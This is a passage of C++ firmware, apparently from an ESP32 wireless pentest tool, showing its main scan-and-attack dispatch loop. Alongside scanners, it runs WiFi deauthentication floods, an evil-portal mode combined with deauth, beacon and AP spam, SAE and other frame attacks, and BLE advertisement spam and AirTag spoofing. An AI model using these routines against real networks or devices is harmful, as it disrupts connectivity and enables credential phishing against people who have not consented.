      this->last_ui_update = millis();
    else
      return;

    display_obj.tft.fillRect(0, (TFT_HEIGHT / 3), TFT_WIDTH, TFT_HEIGHT / 3, TFT_BLACK);

    #ifdef HAS_BT
      if ((currentScanMode == BT_SCAN_FOX_HUNT) && this->fox_hunt_target.active) {
            int targ_rssi = this->fox_hunt_target.rssi;

            #ifdef HAS_MINI_SCREEN
              display_obj.tft.setTextSize(1);
            #else
              display_obj.tft.setTextSize(2);
            #endif

            display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);

            #ifdef HAS_MINI_SCREEN
              display_obj.showCenterText(screenIdentifier(this->fox_hunt_target.name).c_str(), (TFT_HEIGHT / 4), true);
            #else
              display_obj.showCenterText(screenIdentifier(this->fox_hunt_target.name).c_str(), (TFT_HEIGHT / 4), false, 2);
            #endif

            #ifdef HAS_MINI_SCREEN
              display_obj.tft.setTextSize(2);
            #else
              display_obj.tft.setTextSize(3);
            #endif

            display_obj.tft.setTextColor(rssiToColorScaled(targ_rssi), TFT_BLACK);

            #ifdef HAS_MINI_SCREEN
              display_obj.showCenterText(String(targ_rssi).c_str(), (TFT_HEIGHT / 3), false, 2);
            #else
              display_obj.showCenterText(String(targ_rssi).c_str(), (TFT_HEIGHT / 3), false, 3);
            #endif

            display_obj.tft.fillRect(0, (TFT_HEIGHT / 4) * 3, rssiToBarWidth(targ_rssi), 20, rssiToColorScaled(targ_rssi));
            display_obj.tft.fillRect(rssiToBarWidth(targ_rssi), (TFT_HEIGHT / 4) * 3, TFT_WIDTH, 20, TFT_BLACK);
      }
    #endif

    if ((currentScanMode == WIFI_SCAN_SIG_STREN) && this->fox_hunt_target.active) {
          if (marauder::foxHuntTargetIsStale(currentTime, this->fox_hunt_target.last_seen_ms, 1500)) {
            #ifdef HAS_DUAL_BAND
              this->dual_band_channel_index = (this->dual_band_channel_index + 1) % DUAL_BAND_CHANNELS;
              this->changeChannel(this->dual_band_channels[this->dual_band_channel_index]);
            #else
              uint8_t next_channel = marauder::foxHuntNextChannel(this->set_channel, MAX_CHANNEL);
              this->changeChannel(next_channel);
            #endif
          }
          else
            this->changeChannel(this->fox_hunt_target.channel);

          int targ_rssi = this->fox_hunt_target.rssi;

          #ifdef HAS_MINI_SCREEN
            display_obj.tft.setTextSize(1);
          #else
            display_obj.tft.setTextSize(2);
          #endif

          display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);

          #ifdef HAS_MINI_SCREEN
            display_obj.showCenterText(screenIdentifier(this->fox_hunt_target.name).c_str(), (TFT_HEIGHT / 4), true);
          #else
            display_obj.showCenterText(screenIdentifier(this->fox_hunt_target.name).c_str(), (TFT_HEIGHT / 4), false, 2);
          #endif

          #ifdef HAS_MINI_SCREEN
            display_obj.tft.setTextSize(2);
          #else
            display_obj.tft.setTextSize(3);
          #endif

          display_obj.tft.setTextColor(rssiToColorScaled(targ_rssi), TFT_BLACK);

          #ifdef HAS_MINI_SCREEN
            display_obj.showCenterText(String(targ_rssi).c_str(), (TFT_HEIGHT / 3), false, 2);
          #else
            display_obj.showCenterText(String(targ_rssi).c_str(), (TFT_HEIGHT / 3), false, 3);
          #endif

          display_obj.tft.fillRect(0, (TFT_HEIGHT / 4) * 3, rssiToBarWidth(targ_rssi), 20, rssiToColorScaled(targ_rssi));
          display_obj.tft.fillRect(rssiToBarWidth(targ_rssi), (TFT_HEIGHT / 4) * 3, TFT_WIDTH, 20, TFT_BLACK);
    }
  #endif
}

// Function for updating scan status
void WiFiScan::main(uint32_t currentTime)
{
  // WiFi operations
  if ((currentScanMode == WIFI_SCAN_PROBE) ||
  (currentScanMode == WIFI_SCAN_AP) ||
  (currentScanMode == WIFI_SCAN_STATION) ||
  (currentScanMode == WIFI_SCAN_AP_STA) ||
  (currentScanMode == WIFI_SCAN_PWN) ||
  (currentScanMode == WIFI_SCAN_PINESCAN) ||
  (currentScanMode == WIFI_SCAN_MULTISSID) ||
  (currentScanMode == WIFI_SCAN_DEAUTH) ||
  (currentScanMode == WIFI_SCAN_ALL))
  {
    if (currentTime - initTime >= this->channel_hop_delay * HOP_DELAY) {
      initTime = millis();
      channelHop();
    }
    if ((currentScanMode == WIFI_SCAN_AP) || 
        (currentScanMode == WIFI_SCAN_PROBE) ||
        (currentScanMode == WIFI_SCAN_DEAUTH)){
      #ifdef HAS_ILI9341
        this->signalAnalyzerLoop(currentTime);
      #endif
    }
  }
  else if (currentScanMode == WIFI_SCAN_SAE_COMMIT) {
    if (currentTime - initTime >= 250) {
      initTime = millis();
      this->channelHop(true);
    }
  }
  else if (currentScanMode == BT_SCAN_FOX_HUNT) {
    this->runFoxHunt(currentTime);
  }
  else if (currentScanMode == WIFI_SCAN_DETECT_FOLLOW) {
    if (currentTime - initTime >= this->channel_hop_delay * HOP_DELAY) {
      initTime = millis();
      #ifdef HAS_BT
        if (this->ble_scanning) {
          pBLEScan->stop();
          pBLEScan->clearResults();
          this->ble_scanning = false;
        }
        else {
          if (WiFi.scanComplete() != WIFI_SCAN_RUNNING) {
            pBLEScan->start(0, scanCompleteCB, false);
            this->ble_scanning = true;
            return;
          }
        }
      #endif
      channelHop();
    }

    if (currentTime - this->last_ui_update >= 1000) {
      this->last_ui_update = millis();
      this->updateTrackerUI();
    }
  }
  else if ((currentScanMode == REMOTE_ID_SCAN_ALL) ||
           (currentScanMode == REMOTE_ID_SCAN_TARGET)) {
    if (currentTime - initTime >= this->channel_hop_delay * HOP_DELAY) {
      initTime = currentTime;
      hopRemoteIdChannel();
    }
    portENTER_CRITICAL(&remote_id_mux);
    remote_id_store.updateLifecycle(currentTime, REMOTE_ID_STALE_MS);
    remote_id_store.pruneStale(currentTime, REMOTE_ID_EXPIRE_MS,
        remote_id_target_has_uas ? remote_id_target_uas : nullptr,
        remote_id_target_selected ? remote_id_target_mac : nullptr);
    portEXIT_CRITICAL(&remote_id_mux);
    #ifdef HAS_SD
      logRemoteIdGpxPositions(currentTime);
    #endif
    if (currentTime - remote_id_last_render_ms >= 500) {
      remote_id_last_render_ms = currentTime;
      if (currentScanMode == REMOTE_ID_SCAN_TARGET)
        renderRemoteIdTarget();
      else
        renderRemoteIdGlobal();
    }
  }
  else if ((currentScanMode == BT_SCAN_FLOCK) ||
          (currentScanMode == BT_SCAN_IBEACON) ||
          (currentScanMode == BT_SCAN_FLIPPER) ||
          (currentScanMode == BT_SCAN_AIRTAG) ||
          (currentScanMode == BT_SCAN_RAYBAN)) {

    if (currentTime - initTime >= this->channel_hop_delay * HOP_DELAY) {
      initTime = millis();
      #ifdef HAS_BT
        if (this->ble_scanning) {
          pBLEScan->stop();
          this->bt_pending_clear = true;
          const uint32_t callback_wait_started = millis();
          while (bt_cb_busy && millis() - callback_wait_started < 500)
            delay(1);
          // A callback must not be allowed to wedge the UI forever. Stopping the
          // scanner above prevents new callbacks; after the bounded drain any
          // remaining true value is stale state from an early-return path.
          bt_cb_busy = false;
          pBLEScan->clearResults();
          this->bt_pending_clear = false;
          this->ble_scanning = false;
        }
        else {
          if (WiFi.scanComplete() != WIFI_SCAN_RUNNING) {
            #ifdef HAS_NIMBLE_2
              pBLEScan->start(0, false, false); // Scan is in MS
            #else
              pBLEScan->start(0, scanCompleteCB, false);
            #endif
            this->ble_scanning = true;
            return;
          }
        }
      #endif
      if (currentScanMode == BT_SCAN_FLOCK) {
        this->channelHop();
      }
    }

    if (currentScanMode == BT_SCAN_FLOCK) {
      #ifdef HAS_ILI9341
        this->signalAnalyzerLoop(currentTime);
      #endif
    }
  }
  else if (currentScanMode == WIFI_PING_SCAN) {
    this->pingScan();
  }
  else if (currentScanMode == WIFI_ARP_SCAN) {
    this->fullARP(); // GCOVR_EXCL_LINE -- requires a live lwIP station interface.
  }
  else if (currentScanMode == WIFI_PORT_SCAN_ALL) {
    this->portScan(WIFI_PORT_SCAN_ALL);
  }
  else if (currentScanMode == WIFI_SCAN_SSH) {
    this->pingScan(WIFI_SCAN_SSH);
  }
  else if (currentScanMode == WIFI_SCAN_TELNET) {
    this->pingScan(WIFI_SCAN_TELNET);
  }
  else if (currentScanMode == WIFI_SCAN_SMTP) {
    this->pingScan(WIFI_SCAN_SMTP);
  }
  else if (currentScanMode == WIFI_SCAN_DNS) {
    this->pingScan(WIFI_SCAN_DNS);
  }
  else if (currentScanMode == WIFI_SCAN_HTTP) {
    this->pingScan(WIFI_SCAN_HTTP);
  }
  else if (currentScanMode == WIFI_SCAN_HTTPS) {
    this->pingScan(WIFI_SCAN_HTTPS);
  }
  else if (currentScanMode == WIFI_SCAN_RDP) {
    this->pingScan(WIFI_SCAN_RDP);
  }
  else if (currentScanMode == BT_SCAN_AIRTAG_MON) {
    if (currentTime - initTime >= this->channel_hop_delay * 500) {
      initTime = millis();

      #ifdef HAS_BT
        this->bt_pending_clear = true;
        pBLEScan->stop();
        delay(5);
        while (bt_cb_busy)
          delay(100);
        pBLEScan->clearResults();
        this->bt_pending_clear = false;
        pBLEScan->start(0, scanCompleteCB, false);
      #endif

      #ifdef HAS_SCREEN
        display_obj.tft.fillRect(0,
                                (STATUS_BAR_WIDTH * 2) + 1 + EXT_BUTTON_WIDTH,
                                TFT_WIDTH,
                                TFT_HEIGHT - STATUS_BAR_WIDTH + 1,
                                TFT_BLACK);
                                
        display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 2) + CHAR_WIDTH + EXT_BUTTON_WIDTH);
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);

        for (int y = 0; y < airtags->size(); y++) {
          AirTag airtag = airtags->get(y);
          float last_seen_sec = (millis() - airtag.last_seen) / 1000;
          display_obj.tft.println((String)airtag.rssi + " " + (String)last_seen_sec + "s " + screenMac(airtag.mac));
        }
      #endif
    }
  }
  else if (currentScanMode == WIFI_SCAN_SIG_STREN) {
    this->runFoxHunt(currentTime);
  }
  /*else if (currentScanMode == WIFI_SCAN_SIG_STREN) {
    #ifdef HAS_ILI9341
      this->signalAnalyzerLoop(currentTime);
    #endif
    if (currentTime - initTime >= this->channel_hop_delay * 500) {
      initTime = millis();

      this->channelHop(true);

      #ifdef HAS_SCREEN
        display_obj.tft.fillRect(0,
                                (STATUS_BAR_WIDTH * 2) + 1 + EXT_BUTTON_WIDTH,
                                TFT_WIDTH,
                                TFT_HEIGHT - STATUS_BAR_WIDTH + 1,
                                TFT_BLACK);
                                
        #ifdef HAS_MINI_SCREEN
          if (this->filterActive()) {
            display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
            display_obj.showCenterText("(Filtered)", (STATUS_BAR_WIDTH * 1) + CHAR_WIDTH + EXT_BUTTON_WIDTH);
          }
        #endif
        display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 2) + CHAR_WIDTH + EXT_BUTTON_WIDTH);
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);

        for (int y = 0; y < access_points->size(); y++) {
          AccessPoint access_point = access_points->get(y);
          if (access_point.selected) {
            uint16_t color;

            int8_t rssi = access_point.rssi;

            display_obj.tft.print(screenName(access_point.essid) + ": ");
            display_obj.tft.setTextColor(this->rssiToColor(rssi), TFT_BLACK);
            display_obj.tft.println((String)rssi);
            display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
          }
        }
      #endif
    }
  }*/
  else if ((currentScanMode == WIFI_SCAN_CHAN_ANALYZER) ||
          (currentScanMode == BT_SCAN_ANALYZER)) {
    this->signalAnalyzerLoop(currentTime);

    if (currentScanMode == BT_SCAN_ANALYZER) {
      #ifdef HAS_BT
        pBLEScan->stop();
        delay(5);
        pBLEScan->clearResults();
        pBLEScan->start(0, scanCompleteCB, false);
      #endif
    }
  }
  else if (currentScanMode == WIFI_SCAN_CHAN_ACT) {
    this->channelActivityLoop(currentTime);

    if (currentTime - chanActTime >= 100) {
      chanActTime = millis();
      this->channelHop(false, true);
    }
  }
  else if ((currentScanMode == WIFI_SCAN_PACKET_RATE) ||
            (currentScanMode == WIFI_SCAN_RAW_CAPTURE)) {
    if (currentTime - chanActTime >= 100) {
      chanActTime = millis();
      this->channelHop();
    }
    this->packetRateLoop(currentTime);
  }
  else if (currentScanMode == BT_ATTACK_BLERP_CHECK) {
    #ifdef HAS_BT
      blerp_obj.Loop(currentTime);
    #endif
  }
  else if (currentScanMode == BT_ATTACK_FINDMY_LIVE) {
    #ifdef HAS_NIMBLE_2
    this->executeFindMyLive(currentTime);
    #endif
  }
  else if ((currentScanMode == BT_ATTACK_SWIFTPAIR_SPAM) ||
           (currentScanMode == BT_ATTACK_SOUR_APPLE) ||
           (currentScanMode == BT_ATTACK_APPLE_JUICE) ||
           (currentScanMode == BT_ATTACK_SPAM_ALL) ||
           (currentScanMode == BT_ATTACK_SAMSUNG_SPAM) ||
           (currentScanMode == BT_ATTACK_GOOGLE_SPAM) ||
           (currentScanMode == BT_ATTACK_FLIPPER_SPAM) ||
           (currentScanMode == BT_SPOOF_AIRTAG)) {
    #ifdef HAS_BT
      if (currentTime - initTime >= 1000) {
        initTime = millis();
        String displayString = "";
        String displayString2 = "";
        displayString.concat("Advertising Data...");
        for (int x = 0; x < STANDARD_FONT_CHAR_LIMIT; x++)
          displayString2.concat(" ");
        #ifdef HAS_SCREEN
          display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
          display_obj.showCenterText(displayString2.c_str(), TFT_HEIGHT / 2);
          display_obj.showCenterText(displayString.c_str(), TFT_HEIGHT / 2);
        #endif
      }

      if ((currentScanMode == BT_ATTACK_GOOGLE_SPAM) ||
          (currentScanMode == BT_ATTACK_SPAM_ALL))
        this->executeBLESpam(Google);

      if ((currentScanMode == BT_ATTACK_SAMSUNG_SPAM) ||
          (currentScanMode == BT_ATTACK_SPAM_ALL))
        this->executeBLESpam(Samsung);

      if ((currentScanMode == BT_ATTACK_SWIFTPAIR_SPAM) ||
          (currentScanMode == BT_ATTACK_SPAM_ALL))
        this->executeBLESpam(Microsoft);

      if ((currentScanMode == BT_ATTACK_SOUR_APPLE) ||
          (currentScanMode == BT_ATTACK_SPAM_ALL))
        this->executeBLESpam(Apple);

      if ((currentScanMode == BT_ATTACK_APPLE_JUICE) ||
          (currentScanMode == BT_ATTACK_SPAM_ALL))
        this->executeBLESpam(Apple2);

      if ((currentScanMode == BT_ATTACK_FLIPPER_SPAM) ||
          (currentScanMode == BT_ATTACK_SPAM_ALL))
        this->executeBLESpam(FlipperZero);
      
      if (currentScanMode == BT_SPOOF_AIRTAG)
        this->executeBLESpam(Airtag);

    #endif
  }
  else if (currentScanMode == WIFI_SCAN_DISPLAY_AP_INFO) {
    if (currentTime - this->last_ui_update >= 1000) {
      this->last_ui_update = millis();
      this->displayAPStats();
    }
  }
  else if (currentScanMode == WIFI_SCAN_WAR_DRIVE) {
    if (currentTime - initTime >= this->channel_hop_delay * HOP_DELAY)
    {
      initTime = millis();
      #ifdef HAS_GPS
        if (gps_obj.getGpsModuleStatus())
          this->executeWarDrive();
      #endif
    }
    if (currentTime - this->last_ui_update >= 3000) {
      this->last_ui_update = millis();
      this->displayWardriveStats();
    }
  }
  else if (currentScanMode == WIFI_SCAN_GPS_DATA) {
    if (currentTime - initTime >= 5000) {
      this->initTime = millis();
      this->RunGPSInfo();
    }
  }
  else if (currentScanMode == GPS_TRACKER) {
    if (currentTime - initTime >= 1000) {
      this->initTime = millis();
      this->RunGPSInfo(true);
    }
  }
  else if (currentScanMode == WIFI_SCAN_GPS_NMEA) {
    if (currentTime - initTime >= 1000) {
      this->initTime = millis();
      this->RunGPSNmea();
    }
  }
  else if (currentScanMode == WIFI_SCAN_EVIL_PORTAL) {
    if (currentTime - initTime >= (this->channel_hop_delay * HOP_DELAY) / 4) {
      initTime = millis();
      if (this->ep_deauth) {
        for (int i = 0; i < access_points->size(); i++) {
          AccessPoint access_point = access_points->get(i);
          if (access_point.selected) {
            uint8_t dst_mac_bytes[6];
            convertMacStringToUint8("ff:ff:ff:ff:ff:ff", dst_mac_bytes);
            this->sendDeauthFrame(access_point.bssid, access_point.channel, dst_mac_bytes);
          }
        }
      }
    }

    if (evil_portal_obj.ap_index > -1)
      this->changeChannel(access_points->get(evil_portal_obj.ap_index).channel);
    
    evil_portal_obj.main(currentScanMode);
  }
  else if (currentScanMode == WIFI_PACKET_MONITOR)
  {
    #ifdef HAS_SCREEN
      #if defined(HAS_ILI9341) || (defined(MARAUDER_MINI_V3) && !defined(DUAL_MINI_C5)) || \
          defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV) // GCOVR_EXCL_LINE
        packetMonitorMain(currentTime);
      #endif
    #endif
  }
  else if ((currentScanMode == WIFI_SCAN_EAPOL) ||
          (currentScanMode == WIFI_SCAN_ACTIVE_EAPOL))
  {
    //#ifndef HAS_SCREEN
      if (currentTime - initTime >= 2000) {
        initTime = millis();
        this->channelHop();
      }
    //#endif

    this->packetRateLoop(currentTime);
  }
  else if (currentScanMode == WIFI_SCAN_ACTIVE_LIST_EAPOL) {
    if (currentTime - initTime >= 1000) {
      initTime = millis();
      this->channelHop(true);
    }
    this->packetRateLoop(currentTime); 
  }
  else if (currentScanMode == WIFI_ATTACK_AUTH) {
    for (int i = 0; i < 55; i++)
      this->sendProbeAttack(currentTime);

    /*if (currentTime - initTime >= 1000) {
      initTime = millis();
      this->displayTransmitRate();
      packets_sent = 0;
    }*/
  }
  else if ((currentScanMode == WIFI_ATTACK_BAD_MSG) ||
          (currentScanMode == WIFI_ATTACK_BAD_MSG_TARGETED)) {
    if (currentTime - initTime >= 200) {
      this->sendBadMsgAttack(currentTime, currentScanMode == WIFI_ATTACK_BAD_MSG);

    
      initTime = millis();
      //this->displayTransmitRate();
    }
  }
  else if ((currentScanMode == WIFI_ATTACK_SLEEP) ||
          (currentScanMode == WIFI_ATTACK_SLEEP_TARGETED)) {
    if (currentTime - initTime >= 200) {
      this->sendAssocSleepAttack(currentTime, currentScanMode == WIFI_ATTACK_SLEEP);

    
      initTime = millis();
      //this->displayTransmitRate();
    }
  }
  else if (currentScanMode == WIFI_ATTACK_SAE_COMMIT) {
    this->saeAttackLoop(currentTime);
  }
  else if (currentScanMode == WIFI_ATTACK_COOKIE_GUZZLER) {
    this->guzzlerAttackLoop(currentTime);
  }
  else if (currentScanMode == WIFI_ATTACK_DOPPELGANGER) {
    this->doppelAttackLoop(currentTime);
  }
  else if (currentScanMode == WIFI_ATTACK_DEAUTH) {
    uint8_t broadcast_mac[6] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff};
    const bool guided_profile = guided_attack_profile;
    for (int i = 0; i < access_points->size(); i++) {
      AccessPoint access_point = access_points->get(i);
      if (guided_profile) {
        if (access_point.attack_scope == ATTACK_AP_SCOPE_BROADCAST) {
          for (int x = 0; x < 55; ++x)
            this->sendDeauthFrame(access_point.bssid, access_point.channel, broadcast_mac);
        } else if (access_point.attack_scope == ATTACK_AP_SCOPE_ALL_STATIONS ||
                   access_point.attack_scope == ATTACK_AP_SCOPE_PICK_STATIONS) {
          for (int x = 0; x < access_point.stations->size(); ++x) {
            const int station_index = access_point.stations->get(x);
            if (access_point.attack_scope == ATTACK_AP_SCOPE_ALL_STATIONS ||
                stations->get(station_index).selected) {
              for (int y = 0; y < 25; ++y)
                this->sendDeauthFrame(access_point.bssid, access_point.channel,
                                      stations->get(station_index).mac);
            }
          }
        }
      } else if (access_point.selected) {
        uint8_t dst_mac_bytes[6];
        convertMacStringToUint8(this->dst_mac, dst_mac_bytes);
        for (int x = 0; x < 55; x++) {
          this->sendDeauthFrame(access_point.bssid, access_point.channel, dst_mac_bytes);
        }
      }
    }
  }

  else if (currentScanMode == WIFI_ATTACK_DEAUTH_MANUAL) {
    uint8_t dst_mac_bytes[6];
    convertMacStringToUint8(this->dst_mac, dst_mac_bytes);
    for (int i = 0; i < 55; i++) {
      this->sendDeauthFrame(this->src_mac, this->set_channel, dst_mac_bytes);
    }

    if (currentTime - initTime >= 1000) {
      initTime = millis();
      this->displayTransmitRate();
      packets_sent = 0;
    }
  }
  else if (currentScanMode == WIFI_ATTACK_DEAUTH_TARGETED) {
    // Loop through each AP
    for (int x = 0; x < access_points->size(); x++) {
      AccessPoint access_point = access_points->get(x);
      // Only get selected APs
      if (access_point.selected) {
        AccessPoint cur_ap = access_point;
        // Loop through each AP's Station
        for (int i = 0; i < cur_ap.stations->size(); i++) {
          // Only get selected Stations
          if (stations->get(cur_ap.stations->get(i)).selected) {
            Station cur_sta = stations->get(cur_ap.stations->get(i));

            // Send deauths for each selected AP's selected Station
            for (int y = 0; y < 25; y++)
              this->sendDeauthFrame(cur_ap.bssid, cur_ap.channel, cur_sta.mac);

            // Display packets sent on screen
            /*if (currentTime - initTime >= 1000) {
              initTime = millis();
              this->displayTransmitRate();
              packets_sent = 0;
            }*/
          }
        }
      }
    }
  }
  else if ((currentScanMode == WIFI_ATTACK_BEACON_SPAM))
  {
    broadcastRandomSSID(currentTime);

    if (currentTime - initTime >= 1000)
    {
      initTime = millis();
      this->displayTransmitRate();
      packets_sent = 0;
    }
  }
  else if ((currentScanMode == WIFI_ATTACK_BEACON_LIST)) {
    for (int i = 0; i < ssids->size(); i++)
      if (ssids->get(i).selected)
        this->broadcastCustomBeacon(currentTime, ssids->get(i));

    if (currentTime - initTime >= 1000)
    {
      initTime = millis();
      this->displayTransmitRate();
      packets_sent = 0;
    }
  }
  else if ((currentScanMode == WIFI_ATTACK_AP_SPAM) ||
           (currentScanMode == WIFI_ATTACK_CSA) ||
           (currentScanMode == WIFI_ATTACK_QUIET)) {
    for (int i = 0; i < access_points->size(); i++) {
      if (access_points->get(i).selected)
        this->broadcastCustomBeacon(currentTime, access_points->get(i), currentScanMode);
    }

    /*if (currentTime - initTime >= 1000) {
      initTime = millis();
      this->displayTransmitRate();
      packets_sent = 0;
    }*/
  }
  else if ((currentScanMode == WIFI_ATTACK_RICK_ROLL)) {
    if (!rick_roll_identities_ready) {
      generateNamedBeaconSet(
        rick_roll_identities,
        sizeof(rick_roll_identities) / sizeof(rick_roll_identities[0]),
        rick_roll
      );
      rick_roll_identities_ready = true;
    }
    transmitBeaconSet(
      rick_roll_identities,
      sizeof(rick_roll_identities) / sizeof(rick_roll_identities[0]),
      currentTime
    );

    if (currentTime - initTime >= 1000)
    {
      initTime = millis();
      this->displayTransmitRate();
      packets_sent = 0;
    }
  }
  else if ((currentScanMode == WIFI_ATTACK_FUNNY_BEACON)) {
    if (!funny_beacon_identities_ready) {
      generateNamedBeaconSet(
        funny_beacon_identities,
        sizeof(funny_beacon_identities) / sizeof(funny_beacon_identities[0]),
        funny_beacon
      );
      funny_beacon_identities_ready = true;
    }
    transmitBeaconSet(
      funny_beacon_identities,
      sizeof(funny_beacon_identities) / sizeof(funny_beacon_identities[0]),
      currentTime
    );

    if (currentTime - initTime >= 1000)
    {
      initTime = millis();
      this->displayTransmitRate();
      packets_sent = 0;
    }
  }
  #ifdef HAS_GPS
    else if ((currentScanMode == WIFI_SCAN_OFF))
      if(gps_obj.queue_enabled())
        gps_obj.disable_queue();
  #endif

  if ((WiFi.status() == WL_CONNECTED) || (WiFi.softAPIP() != IPAddress(0,0,0,0))) {
    this->wifi_connected = true;
    this->wifi_initialized = true;
  }
  else {
    this->wifi_connected = false;
  }
}

#include "WiFiScanRemoteId.h"
